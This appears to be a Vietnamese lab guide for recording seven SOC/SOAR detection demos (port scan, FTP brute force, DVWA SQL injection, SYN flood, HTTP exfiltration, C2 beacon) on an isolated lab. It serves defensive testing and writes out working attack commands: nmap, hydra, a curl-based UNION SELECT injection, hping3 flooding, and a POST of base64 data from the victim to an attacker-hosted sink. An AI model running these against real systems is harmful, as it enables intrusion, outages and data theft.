# Hướng dẫn quay 7 use case (UC01–UC07) — lập 2026-12-04

Lệnh gốc lấy từ `Đồ án/LAB/04_scripts/UCxx/` (Đồ án 1), chỉnh IP/cổng cho đúng lab Đồ án 2 (VIC =
`10.10.10.20` có mgmt, dùng cho UC02/UC05 để containment thực thi được; MS2 = `10.10.10.30` không có
mgmt — chỉ dùng cho UC không cần phản ứng).

## Phát hiện quan trọng phải biết TRƯỚC khi quay (đọc trước khi quay bất kỳ UC nào)

Đọc `soar/integration/heuristics.py`: pipeline này **chỉ có 2 heuristic tự suy ra alert từ Zeek**
(`ftp_530`/`ftp_conn` cho UC02, `conn_s0` cho UC05). **UC01, UC03, UC04, UC06, UC07 không có heuristic
riêng** — pipeline AI/SOAR của bạn **chỉ nhận được gì khi Suricata thật sự bắn 1 alert** cho đúng traffic
đó. Nếu rule Suricata không khớp (vd. ET ruleset không có rule khớp payload UNION SELECT của DVWA, hoặc
không có rule nào cho một POST HTTP thường/beacon định kỳ), **Telegram sẽ hoàn toàn im lặng** — không
phải AI trả lời sai, mà vì chưa có alert nào để AI phân tích.

→ Với UC01, UC03, UC04, UC06, UC07: **sau khi chạy traffic, luôn mở SOC Console → Alerts TRƯỚC**, xem có
alert nào sinh ra không, rồi mới chờ Telegram (đợi thêm ~5-7 phút nếu có alert, vì `zeek_delay_seconds=300`
+ `alert_merge_window_seconds=120`). Nếu không có alert, vẫn quay được phần "SO ghi nhận log" trực tiếp
trên SOC Console (Zeek http.log/ftp.log/files.log) làm bằng chứng NSM cho báo cáo — chỉ là phần AI/SOAR
không có gì để chạy, nói rõ điều đó trong báo cáo (giới hạn thật của lab, không phải lỗi che được).

Mọi alert (bất kể UC nào) đều bị hoãn `zeek_delay_seconds=300` giây rồi mới đóng bundle gọi AI — luôn
đợi khoảng 6-8 phút sau khi traffic kết thúc mới có tin Telegram.

**Quy tắc nút bấm chung** (đọc code `soar/telegram/bot.py`): Telegram **chỉ có nút** khi hệ thống đề
xuất một hành động (`action != none`) — hiện tại chỉ UC02 (`brute-force-ftp`) và UC05 (`dos`) có policy
khớp nên có thể ra nút **🔍 Bằng chứng / 🧠 Phân tích AI / ✅ Duyệt / ⛔ Từ chối**. Với UC01, UC03, UC04,
UC06, UC07: dù có alert và AI phân tích xong, tin nhắn **không có nút nào** (toàn bộ bằng chứng + phân
tích đã nằm sẵn trong nội dung tin, không cần bấm để xem) — đây là hành vi đúng theo thiết kế (không có
policy cho các label `recon/ftp-abuse/sqli/exfil/c2`), không phải lỗi.

---

## UC01 — Port scan (triage, không auto-response)

- **Trạng thái thật:** chưa chạy qua pipeline AI/SOAR của Đồ án 2 (chỉ chạy ở Đồ án 1, nhằm MS2).
- **Lệnh (trên Kali, cần `sudo` vì `nmap -sS`):**
  ```bash
  sudo nmap -sS -p 1-1024 -T4 10.10.10.30
  ```
  (MS2 không có mgmt NIC nên không thể containment — giữ nguyên MS2 làm nạn nhân, đúng thiết kế UC01
  "không auto-response".)
- **Mong đợi Telegram:** CHỈ có nếu Suricata có rule scan khớp (vd ET SCAN) — SO (so-eval) có thể đã bật
  sẵn category này hoặc không, **chưa xác nhận**. Nếu có: tin không nút, nội dung gồm `attacker=10.10.10.10`,
  evidence `zeek_conn_summary` nhiều cổng `S0`/`REJ`, label kỳ vọng `recon`, severity thấp/TB, **không đề
  xuất hành động**.
- **Cảnh báo AI có thể sai:** `docs/kb/attack_indicators.md` chỉ có KB-RECON (dấu hiệu + T1046), không có
  kết luận sẵn — AI phải tự so dữ liệu, có thể nhầm singular alert thành không đủ bằng chứng nếu chỉ có 1
  alert đơn (so với "nhiều cổng"). Nếu không có alert Suricata, không có gì để quay ở Telegram — chuyển
  sang quay trực tiếp SOC Console (Hunt `event.dataset:conn AND conn.conn_state:S0`).
- **Bấm nút nào, lúc nào:** không có nút (action=none theo thiết kế, xem phần "Quy tắc nút bấm chung").

## UC02 — Brute-force FTP (triage + response demo) — ĐÃ chạy thật nhiều lần

- **Trạng thái thật:** đã chạy thật trên lab 4 lần (Đợt 7-10), audit xác nhận đúng `label=brute-force-ftp`,
  `action=none` khi thiếu `ftp.log`/PCAP (xem `docs/BAO_CAO_VM5_THAT.md`). Chưa từng thử approve dẫn tới
  containment **thật** (luôn DRY-RUN).
- **Lệnh (trên Kali — đúng câu đã dùng thật, KHÔNG dùng lại script Đồ án 1 nhằm MS2):**
  ```bash
  seq -f 'sai%g' 1 40 > /tmp/ftp-sai.txt
  hydra -l labuser -P /tmp/ftp-sai.txt -t 4 -V ftp://10.10.10.20
  ```
  (Tiền quyết: VIC đang chạy `vsftpd` ở `10.10.10.20:21`, có user `labuser`.)
- **Mong đợi Telegram:** `🚨 ... ET SCAN Potential FTP Brute-Force attempt response`, dòng gộp
  `🔁 N cảnh báo giống nhau đã gộp`, `label=brute-force-ftp`. Nếu Evidence Bundle có đủ `sid=2002383` +
  `resp_p=21` + `sessions≥10` (policy `PCY-CONTAIN-FTP-BRUTE`) → có **đề xuất** `propose_contain_ip` +
  4 nút **🔍 Bằng chứng / 🧠 Phân tích AI / ✅ Duyệt / ⛔ Từ chối**. Nếu thiếu `ftp.log`/PCAP → vẫn ra
  label đúng nhưng **không đề xuất hành động** (đã xảy ra thật ở Đợt 9/10 — không phải lỗi).
- **Cảnh báo AI có thể sai:** không — đây là UC đã kiểm chứng ổn định nhất.
- **Bấm nút nào, lúc nào:** nếu tin có 4 nút: bấm **🔍 Bằng chứng** rồi **🧠 Phân tích AI** trước (quay cả 2
  phản hồi), rồi **✅ Duyệt**. Bấm Duyệt chính là phần "con người kiểm soát" — đây **không phải bước thừa
  phải quay nhanh cho qua**: nói rõ trong video đây là bước phê duyệt bắt buộc trước khi hệ thống chặn,
  AI không tự quyết. Xem thêm mục "Quay cảnh tự gỡ chặn" cuối file.

## UC03 — FTP abuse (triage only)

- **Trạng thái thật:** chưa chạy trên Đồ án 2. Không có heuristic riêng (xem cảnh báo đầu file) — **rất
  có khả năng không có alert Suricata nào cho RETR/STOR thường**, vì đây là hành vi hợp lệ về giao thức,
  Suricata không có rule cho nó. Spec kỳ vọng Zeek `ftp.log` làm bằng chứng chính nhưng code hiện tại
  không tự mở bundle từ `ftp.log` đơn lẻ (chỉ heuristics UC02/UC05 tự sinh alert từ Zeek).
- **Lệnh (trên Kali, dùng lại credential `labuser` của UC02 — đổi mật khẩu đúng thay vì sai):**
  ```bash
  echo "lab-uc03-test-$(date +%s)" > /tmp/uc03_test.txt
  ftp -n 10.10.10.20 <<'EOF'
  user labuser <mật khẩu đúng của labuser>
  put /tmp/uc03_test.txt uc03_test.txt
  get uc03_test.txt /tmp/uc03_test_down.txt
  ls
  EOF
  ```
- **Mong đợi Telegram:** **nhiều khả năng KHÔNG CÓ gì** (xem lý do trên). Nếu có alert phụ trợ nào khác
  xảy ra trùng lúc (vd còn sót rule brute-force do thử sai mật khẩu trước đó) thì mới có tin, và nó sẽ
  không mô tả đúng hành vi RETR/STOR.
- **Cảnh báo AI có thể sai:** nếu không có đường vào alert, AI không chạy — **không quay được qua
  Telegram**. Quay trực tiếp SOC Console: Hunt `event.dataset:ftp` xem `ftp.log` có `RETR`/`STOR` đúng
  phiên, kèm `files.log` tương ứng. Nói trong video: "đây là giám sát, không phải block — AI/SOAR demo ở
  UC02/05, UC03 chỉ cần NSM ghi lại đúng hành vi."
- **Bấm nút nào, lúc nào:** không có nút.

## UC04 — SQL Injection (triage, response tùy chọn)

- **Trạng thái thật:** chưa chạy trên Đồ án 2. DVWA từng cài trên chính VIC này ở Đồ án 1
  (`10.10.10.20/DVWA`, security level `low`, câu UNION SELECT 2 cột đã xác nhận đúng số cột lúc đó) —
  **cần tự kiểm lại trước khi quay** vì VIC có thể đã bị snapshot/khôi phục từ lúc đó: mở
  `http://10.10.10.20/DVWA/setup.php`, nếu DB lỗi thì bấm "Create / Reset Database"; đăng nhập
  `admin`/`password` → DVWA Security → chọn `Low` → Submit.
- **Lệnh (trên Kali):**
  ```bash
  JAR=/tmp/uc04_cookies.txt; rm -f "$JAR"
  BASE=http://10.10.10.20/DVWA
  TOKEN=$(curl -s -c "$JAR" "$BASE/login.php" | grep -oP "user_token' value='[a-f0-9]+" | grep -oP '[a-f0-9]{32}')
  curl -s -b "$JAR" -c "$JAR" -d "username=admin&password=password&Login=Login&user_token=${TOKEN}" "$BASE/login.php" -o /dev/null
  TOKEN2=$(curl -s -b "$JAR" "$BASE/security.php" | grep -oP "user_token' value='[a-f0-9]+" | grep -oP '[a-f0-9]{32}')
  curl -s -b "$JAR" -c "$JAR" -d "security=low&seclev_submit=Submit&user_token=${TOKEN2}" "$BASE/security.php" -o /dev/null
  curl -s -b "$JAR" -G "$BASE/vulnerabilities/sqli/" --data-urlencode "id=1' UNION SELECT NULL,NULL-- -" --data-urlencode "Submit=Submit" -o /tmp/uc04_sqli.html
  curl -s -b "$JAR" -G "$BASE/vulnerabilities/sqli/" --data-urlencode "id=1" --data-urlencode "Submit=Submit" -o /tmp/uc04_normal.html
  ```
  (Nếu UNION SELECT NULL,NULL lỗi — tức DVWA bản này không phải 2 cột — thử tăng dần `NULL,NULL,NULL...`
  hoặc dùng `ORDER BY n--` tăng `n` tới khi lỗi, để biết đúng số cột. Không ảnh hưởng tới việc NSM ghi
  nhận payload: dù khai thác sai số cột, Suricata/Zeek vẫn thấy chuỗi `UNION SELECT` trong URI.)
- **Mong đợi Telegram:** phụ thuộc Suricata có rule generic SQLi/UNION SELECT đang bật không — **chưa xác
  nhận**. Nếu có: label kỳ vọng `sqli`, không có policy khớp nên **không nút**, nội dung nêu payload từ
  `http.log`.
- **Cảnh báo AI có thể sai:** AI phải tự phân biệt "thử" vs "thành công" (cần response lỗi DBMS) — nếu
  response không rõ lỗi SQL, AI có thể mô tả mơ hồ, đây là đúng thiết kế (spec yêu cầu thận trọng, không
  khẳng định "thành công" nếu thiếu dấu hiệu). Nếu không có alert, không có gì trên Telegram — quay SOC
  Console Hunt `event.dataset:http` xem `http.log` có URI chứa `UNION+SELECT`.
- **Bấm nút nào, lúc nào:** không có nút (trừ khi bạn tự thêm policy cho `sqli`, ngoài phạm vi hiện tại).

## UC05 — DoS/flood (triage + response demo) — CHƯA kiểm chứng thật

- **Trạng thái thật:** chưa chạy thật lần nào trên pipeline này. `docs/OPEN_ITEMS.md` đã ghi ngưỡng policy
  (`S0 ≥ 100` tổng, và `≥ 20 trong 10 giây`) **chưa xác minh**. Khuyến nghị: chạy thử 1 lần KHÔNG quay để
  chắc ăn trước, rồi mới quay lần "thật" cho video.
- **Lệnh (trên Kali, cần `sudo` vì `hping3` gửi SYN thô; nhằm cổng 21 của VIC — dùng lại đúng dịch vụ
  `vsftpd` sẵn có của UC02, không cần cài gì thêm):**
  ```bash
  sudo hping3 -S -p 21 -i u500 -c 16000 10.10.10.20
  ```
  (`u500` ≈ 2000 gói/giây, `16000` gói ≈ 8 giây, giống thông số đã dùng ở Đồ án 1 nhằm MS2 — áp dụng vào
  VIC chưa được kiểm chứng, có thể cần tăng `-c` nếu không đủ ngưỡng, hoặc giảm `-i` nếu VIC bị treo.)
- **Mong đợi Telegram:** không cần Suricata — heuristic Zeek `conn_s0` tự sinh alert
  `SOAR zeek-heuristic: SYN flood (S0) single source` nếu đủ ngưỡng. Nếu đạt policy `PCY-CONTAIN-DOS`:
  đề xuất `propose_contain_ip`, 4 nút giống UC02, hạn phê duyệt + hành động **15 phút** (ngắn hơn UC02).
  Nếu không đủ `S0` (VD VIC trả lời nhanh, không kịp sinh S0): chỉ có alert heuristic nhưng không đủ để
  policy cho phép chặn → không nút.
- **Cảnh báo AI có thể sai:** AI phải tự nói rõ đây là DoS **một nguồn**, không phải DDoS — kiểm trong tin
  Telegram có đúng chữ đó không; nếu AI gọi nhầm "DDoS" thì ghi lại làm bằng chứng cho phần đánh giá
  hallucination của báo cáo (không phải lỗi bạn, là dữ liệu cho mục 14 của spec).
- **Bấm nút nào, lúc nào:** giống UC02 — Bằng chứng → Phân tích AI → Duyệt. Vì hạn chỉ 15 phút, bấm Duyệt
  sớm (trong vài phút đầu khi tin tới) để còn đủ thời gian quay phần phản ứng trước khi hết hạn phê duyệt.

## UC06 — HTTP exfiltration (triage only, cẩn trọng)

- **Trạng thái thật:** chưa chạy trên Đồ án 2.
- **Lệnh (2 máy, Kali trước, VIC sau):**
  ```bash
  # Trên Kali — mở sink, để chạy nền trong lúc quay
  python3 -I -c '
  from http.server import BaseHTTPRequestHandler, HTTPServer
  class Sink(BaseHTTPRequestHandler):
      def do_POST(self):
          n = int(self.headers.get("Content-Length", 0)); body = self.rfile.read(n)
          print(f"[sink] {self.path} len={n} body={body[:64]!r}")
          self.send_response(200); self.end_headers(); self.wfile.write(b"OK")
  HTTPServer(("10.10.10.10", 8080), Sink).serve_forever()
  '
  ```
  ```bash
  # Trên VIC, sau khi sink đã chạy
  echo "lab-test-data-123" | base64 | curl -s -X POST --data-binary @- http://10.10.10.10:8080/upload
  ```
- **Mong đợi Telegram:** không có rule Suricata nào khớp 1 POST thường tới cổng 8080 tuỳ ý — **gần như
  chắc chắn không có gì** trên Telegram. Đây đúng với spec (UC06 dựa `http.log` + PCAP làm bằng chứng
  NSM, không kỳ vọng alert).
- **Cảnh báo AI có thể sai:** không áp dụng được (không có đường vào alert). Quay trực tiếp SOC Console:
  Hunt `event.dataset:http AND http.response.status_code:200 AND destination.port:8080`, mở PCAP nếu có,
  dùng CyberChef giải base64 — đúng ý spec "một HTTP POST lớn chỉ là dấu hiệu, cần giải mã PCAP mới xác
  nhận".
- **Bấm nút nào, lúc nào:** không có nút.

## UC07 — Malware/C2 (triage, response có điều kiện)

- **Trạng thái thật:** chưa chạy trên Đồ án 2.
- **Lệnh (Kali trước, VIC sau):**
  ```bash
  # Trên Kali
  mkdir -p www_root && cd www_root
  head -c 65536 /dev/urandom > testfile.bin
  sha256sum testfile.bin | tee testfile.sha256
  : > beacon
  python3 -m http.server 8000 --bind 10.10.10.10
  ```
  ```bash
  # Trên VIC, sau khi Kali đang phục vụ
  curl -O http://10.10.10.10:8000/testfile.bin
  sha256sum testfile.bin   # so với testfile.sha256 bên Kali
  for i in $(seq 1 10); do curl -s http://10.10.10.10:8000/beacon >/dev/null; sleep 30; done
  ```
- **Mong đợi Telegram:** cũng gần như chắc chắn không có gì (không có rule Suricata cho 1 GET file +
  beacon định kỳ tới cổng tuỳ ý, Zeek hashing `files.log` cần bật riêng và chưa xác nhận đã bật).
- **Cảnh báo AI có thể sai:** không áp dụng (không có đường vào alert). Quay SOC Console: Hunt
  `event.dataset:files` xem hash (nếu hashing bật) và `event.dataset:conn` xem nhịp kết nối 30 giây đều
  nhau tới cùng đích — đúng ý spec "tương quan network↔host, không khẳng định tuyệt đối C2".
- **Bấm nút nào, lúc nào:** không có nút.

---

## Quay cảnh tự gỡ chặn (UC02/UC05, chỉ áp dụng khi action có nút Duyệt)

Mặc định checklist chạy **DRY-RUN**: bấm Duyệt chỉ ghi nhận `active [DRY-RUN]`, không chặn Kali thật và
**không tự gỡ** theo đúng nghĩa iptables (vì chưa áp gì để gỡ) — nhưng reconciler vẫn chuyển trạng thái
đúng lúc hết hạn (`approval_expired`/`expired`) trong audit, có thể quay màn hình audit/Telegram lúc đó.

Muốn quay **gỡ chặn thật tự động sau khi hết hạn** (không phải do bạn bấm ↩️ Gỡ chặn tay) cần bật
`SOAR_EXECUTOR_LIVE=1` (xem `docs/CHECKLIST_CUOI.md` mục D) — rủi ro thật (chặn Kali thật trên VIC) và
phải chờ đúng 15-30 phút thật mới hết hạn. Hai lựa chọn:

1. **An toàn, nhanh:** cứ dùng DRY-RUN, bấm **↩️ Gỡ chặn** tay để quay luồng rollback (vẫn đúng luồng
   code, chỉ khác "tự" vs "tay") — đủ cho yêu cầu "✅ Approve→contain→rollback" của spec.
2. **Thật, chậm:** bật LIVE (mục D CHECKLIST_CUOI.md), tấn công, Duyệt, rồi **chờ đúng 15 phút (UC05) hoặc
   30 phút (UC02)** không bấm Gỡ chặn tay — quay lúc hệ thống tự gỡ (`auto_unblock_on_expiry`). Muốn rút
   ngắn thời gian chờ để quay nhanh hơn: sửa tạm `max_action_duration_minutes` trong
   `config/policies/PCY-CONTAIN-*.yaml` xuống 2-3 phút trên VM5, restart dịch vụ, quay, **rồi đổi lại giá
   trị thật và restart lần nữa** (ghi chú rõ khi báo cáo đây là chỉnh để quay nhanh, không phải cấu hình
   dùng thật — rủi ro: thời hạn ngắn làm policy bảo vệ yếu hơn trong lúc thử).
